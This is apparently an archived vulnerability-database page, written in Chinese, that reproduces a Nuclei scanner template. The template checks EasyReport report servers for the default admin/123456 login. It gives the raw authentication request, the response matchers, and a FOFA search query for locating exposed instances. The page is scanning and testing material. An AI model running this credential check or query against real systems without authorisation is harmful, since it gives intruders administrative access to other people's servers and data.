---
title: 'easyreport-default-login: EasyReport - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EasyReport
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/easyreport/easyreport-default-login.yaml
biupoc_url: https://poc.biu.life/ti/jNvLLcyAdHPCpanS8HWtPcA98RS14dRCdjnCUbRQkhT8MiHQShfIMhpmSuyuHHGpPtYGTFDVDeULurrAY9Y2ODw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/easyreport/easyreport-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://nuclei-templates.com/vulnerability/dast/
- https://easy.report/Account/Login
- https://www.easyreportpro.com/signin.cfm
- https://easyreports.ntfy.pl/
- http://www.easyreport.io/
---

# easyreport-default-login: EasyReport - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jNvLLcyAdHPCpanS8HWtPcA98RS14dRCdjnCUbRQkhT8MiHQShfIMhpmSuyuHHGpPtYGTFDVDeULurrAY9Y2ODw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EasyReport
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: easyreport-default-login

info:
  name: EasyReport - Default Login
  author: SleepingBag945
  severity: high
  classification:
    cwe-id: CWE-798
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="EasyReport-A Sample and Easy to Use Web Reporting System"
  tags: easyreport,default-login,vuln

http:
  - raw:
      - |
        POST /member/authenticate HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/javascript, */*; q=0.01
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        X-Requested-With: XMLHttpRequest

        account={{username}}&password={{password}}&rememberMe=false

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - 123456

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"code":'
          - '"detailMsg":'
          - '"data":true'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 490a00463044022041104e7956589ecdba959983f3c7320ef45cd2aa30abf7be561f256e872ceb1c0220284bb65d24c2539088264f53cd58ab2855950d7a6b10f80954b1e83d3b8bde25:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_easyreport-default-login-easyreport-default-login.yaml`](../../pocs/2025/2025_easyreport-default-login-easyreport-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/easyreport/easyreport-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.6.2
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://nuclei-templates.com/vulnerability/dast/
- https://easy.report/Account/Login
- https://www.easyreportpro.com/signin.cfm
- https://easyreports.ntfy.pl/
- http://www.easyreport.io/
